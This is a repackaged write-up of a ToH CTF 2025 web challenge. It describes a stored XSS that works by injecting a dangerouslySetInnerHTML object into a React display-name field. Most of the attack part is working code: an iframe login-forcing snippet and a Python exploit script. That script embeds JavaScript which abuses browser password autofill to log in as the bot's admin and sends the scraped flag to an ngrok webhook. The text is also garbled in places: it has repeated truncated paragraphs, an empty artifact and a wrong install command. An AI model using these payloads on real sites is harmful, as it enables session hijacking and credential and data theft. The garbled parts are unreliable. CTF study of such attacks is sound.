# Completely Dangerouswriteup @ ToH CTF 2025

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1449C7F8C91A134A`
> Repository: TowerofHanoi/ToH-CTF-2025-Challenges
> Original path: web/web-completely-dangerous/solution/README.md
> Source: https://github.com/TowerofHanoi/ToH-CTF-2025-Challenges/blob/c1e728b67ba618447b38bc69a53f81cfa64cd274/web/web-completely-dangerous/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** ToH CTF 2025 Challenges
**Difficulty:** 

## Description

1. TL;DR 2. Source code 3. Exploitation 4. Exploit script

## Concept

1. TL;DR 2. Source code 3. Exploitation 4. Exploit script

## Objective

Reproduce the documented solution for Completely Dangerouswriteup @ ToH CTF 2025 and recover the flag.

## Prerequisites

- Install: pip install requirements.txt

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Source code
- 2. Source code (command 2)
- 2. Source code (command 3)
- 3. Exploitation

## Tools

python, file

## Phases

### exploitation: 2. Source code

The bot uses a custom firefox profile, where we find in bot/firefox_profile/logins.json the credentials saved. We can't see the credentials directly because they are encrypted. But we can either use the key4.db file or starting a firefox instance with the profile to see the credentials, which in this case are admin and testpaswd. Credentials in the remote server are different, so we can use those just to test locally. In React and many other frameworks, when you render a string directly with the

Documented artifact:
// app/dashboard/page.tsx
...
69: Username: {user.username}
70: {userSettings?.displayName && (
71:   Display Name: 
72: )}
...

### exploitation: 2. Source code (command 2)

The bot uses a custom firefox profile, where we find in bot/firefox_profile/logins.json the credentials saved. We can't see the credentials directly because they are encrypted. But we can either use the key4.db file or starting a firefox instance with the profile to see the credentials, which in this case are admin and testpaswd. Credentials in the remote server are different, so we can use those just to test locally. In React and many other frameworks, when you render a string directly with the

Documented artifact:
// app/api/userSettings/route.ts
...
export async function POST(request: NextRequest) {
  ...
    const { displayName } = await request.json();

    const db = getDatabase();
    const success = await db.updateUserSettings(user.id, {
      displayName
    });
...

### exploitation: 2. Source code (command 3)

The bot uses a custom firefox profile, where we find in bot/firefox_profile/logins.json the credentials saved. We can't see the credentials directly because they are encrypted. But we can either use the key4.db file or starting a firefox instance with the profile to see the credentials, which in this case are admin and testpaswd. Credentials in the remote server are different, so we can use those just to test locally. In React and many other frameworks, when you render a string directly with the

Documented artifact:
// lib/database.ts
...
  async updateUserSettings(userId: number, settings?: UserSettings): Promise {
    try {
      const finalSettings = settings || EMPTY_USER_SETTINGS;
      
      await this.run(`
        INSERT OR REPLACE INTO user_settings 
        (user_id, display_name)
        VALUES (?, ?)
      `, [
        userId,
        JSON.stringify(finalSettings.displayName || EMPTY_USER_SETTINGS.displayName)
      ]);
      return true;
    } catch (error) {
      console.error('Error updating user settings:', error);
      return false;
    }
  }
...

### exploitation: 3. Exploitation

To exploit this vulnerability we can craft a UserSettings with the key dangerouslySetInnerHTML with a value of {"html": "payloadxss"} into the displayName field with a POST to /api/settings, while we're logged in. This will store the xss payload to the logged user and execute the script when the dashboard of that user is loaded. We now need to have the bot visit our page with the XSS payload. The bot though is already logged in, and we need the bot to have a session with the user that has the XS

Documented artifact:

  const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
  x = async () => {
    // await sleep(1000);
    xframe = document.getElementById("x-frame");
    xframe.contentWindow.fetch("{{ app_url }}/api/login", {
      method: "POST",
      mode: "no-cors",
      credentials: "include",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        username: "{{ username }}",
        password: "{{ password }}",
      }),
    });
    await sleep(1000);
    xframe.src = "{{ app_url }}/dashboard";
    // xss should trigger now
  };
  x();

**Expected:** shown in the bot.

### exploitation: 3. Exploitation (command 2)

To exploit this vulnerability we can craft a UserSettings with the key dangerouslySetInnerHTML with a value of {"html": "payloadxss"} into the displayName field with a POST to /api/settings, while we're logged in. This will store the xss payload to the logged user and execute the script when the dashboard of that user is loaded. We now need to have the bot visit our page with the XSS payload. The bot though is already logged in, and we need the bot to have a session with the user that has the XS

```js
// bot.js
...

// Launch Firefox with custom profile using persistent context
context = await firefox.launchPersistentContext(tempProfilePath, {
  headless: true,
  ignoreHTTPSErrors: true,
  acceptDownloads: false,
  firefoxUserPrefs: {
    'signon.rememberSignons': true,
    'signon.autofillForms': true,
  }
});

...

await page.click('a:has-text("Settings")');
// Fill in settings form
await page.waitForSelector('input[name="displayName"]', { timeout: 5000 });
console.log(`[+] Filling settings form with flag: ${FLAG}`);
await page.fill('input[name="displayName"]', FLAG);

...
```

**Expected:** shown in the bot.

### exploitation: 3. Exploitation (command 3)

To exploit this vulnerability we can craft a UserSettings with the key dangerouslySetInnerHTML with a value of {"html": "payloadxss"} into the displayName field with a POST to /api/settings, while we're logged in. This will store the xss payload to the logged user and execute the script when the dashboard of that user is loaded. We now need to have the bot visit our page with the XSS payload. The bot though is already logged in, and we need the bot to have a session with the user that has the XS

Documented artifact:

**Expected:** shown in the bot.

### exploitation: 4. Exploit script

In order to run the exploit, you need to have installed the required packages: Then you can run the exploit with:

```py
import requests
from pyngrok import ngrok
import sys

s = requests.Session()
# ignore cert errors, needed for local testing
s.verify = False

# check for LOCAL or REMOTE
local = sys.argv[1] != 'remote' if len(sys.argv) > 1 else True

bot_url = "http://localhost:5001"
if not local:
    bot_url = "https://bot.completely-dangerous.ctf.towerofhanoi.it"
app_url = "https://localhost:5000"
if not local:
    app_url = "https://completely-dangerous.ctf.towerofhanoi.it"

ngrok_tunnel = ngrok.connect(5050)
webhook_url = ngrok_tunnel.public_url

username='xssthis'
password=<REDACTED_SECRET>'

from flask import Flask, render_template

app = Flask(__name__)

@app.route('/x', methods=['GET'])
def x():
    bot_credentials_app_url = "https://chall:5000" if local else app_url
    return render_template('x.html', username=username, password=<REDACTED_SECRET>, app_url=bot_credentials_app_url)

import base64
from threading import Thread

def encode_base64(data):
    """Encode data to base64."""
    if isinstance(data, str):
        data = data.encode('utf-8')
    return base64.b64encode(data).decode('utf-8')

xss_payload = f"""
const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
(async () => {{
    w = window.open('/')
    await sleep(1000);
    logoutbtn = w.document.getElementsByClassName('logout-btn')
    if (logoutbtn.length > 0) {{
        // click logout button if exists
        w.document.getElementsByClassName('logout-btn')[0].click();
        await sleep(500);
    }}
    // look for Login tag and click it
    w.document.querySelector('a[href="/login"]').click();
    // wait for autofill
    await sleep(1000);
    w.document.getElementsByClassName('btn')[0].click();
    // wait for redirect / login
    await sleep(1000);
    // extract flag from body
    const body = w.document.body.innerHTML;
    const flagMatch = body.match(/toh\\{{([^}}]+)\\}}/);
    if (flagMatch) {{
        const flag = flagMatch[1];
        fetch('{webhook_url}/?flag=' + encodeURIComponent(flag), {{ 'mode': 'no-cors' }});
    }} else {{
        console.error('Flag not found in body:', body);
    }}
}})();

"""

def store_xss_payload():
    # assuming session has user authentication
    # Create settings with XSS payload
    payload = {
        "displayName": {
            # "children": "",
            # "style": {"color": "red"},
            "dangerouslySetInnerHTML": {
                "__html": ""
            }
        }
    }
    response = s.post(f"{app_url}/api/settings", json=payload)
    if response.status_code == 200:
        print("XSS payload stored successfully.")
    else:
        print(f"Failed to store XSS payload. Status code: {response.status_code}")
        print("Response:", response.text)
    return response

def register(username, password):
    # Register a new user
    payload = {
        "username": username,
        "password": password
    }
    response = s.post(f"{app_url}/api/register", json=payload)
    if response.status_code == 201:
        print("User registered successfully.")
    else:
        print(f"Failed to register user. Status code: {response.status_code}")
        print("Response:", response.text)
    return response

def login(username, password):
    # Login the user
    payload = {
        "username": username,
        "password": password
    }
    response = s.post(f"{app_url}/api/login", json=payload)
    if response.status_code == 200:
        print("User logged in successfully.")
        print("Token:", response.cookies.get("auth-token"))
    else:
        print(f"Failed to login. Status code: {response.status_code}")
        print("Response:", response.text)
    return response

def bot_visit(url):
    # Visit the bot URL
    response = requests.post(f"{bot_url}/visit", json={"url": url})
    if response.status_code == 200:
        print(f"Bot visited {url} successfully.")
        print("Response:", response.text)
    else:
        print(f"Failed to visit {url}. Status code: {response.status_code}")
        print("Response:", response.text)
    return response

def exploit():
    global username, password

    register(username, password)
    login(username, password)
    store_xss_payload()
    bot_visit(f"{webhook_url}/x")

if __name__ == "__main__":
    print("Starting exploit...")
    Thread(target=app.run, kwargs={'host': '0.0.0.0', 'port': 5050}, daemon=True).start()
    exploit()
    print('Listening for flag in webhook...')
    # sleep until the flag is received
    import time
    time.sleep(100)  # wait for 100 seconds
    print('Exiting...')
```

### exploitation: 4. Exploit script (command 2)

In order to run the exploit, you need to have installed the required packages: Then you can run the exploit with:

```bash
pip install requirements.txt
```

### exploitation: 4. Exploit script (command 3)

In order to run the exploit, you need to have installed the required packages: Then you can run the exploit with:

```bash
python exploit.py [local|remote]
```

## Source

- Repository: `TowerofHanoi/ToH-CTF-2025-Challenges`
- Path: `web/web-completely-dangerous/solution/README.md`
- Commit: `c1e728b67ba618447b38bc69a53f81cfa64cd274`
- URL: https://github.com/TowerofHanoi/ToH-CTF-2025-Challenges/blob/c1e728b67ba618447b38bc69a53f81cfa64cd274/web/web-completely-dangerous/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
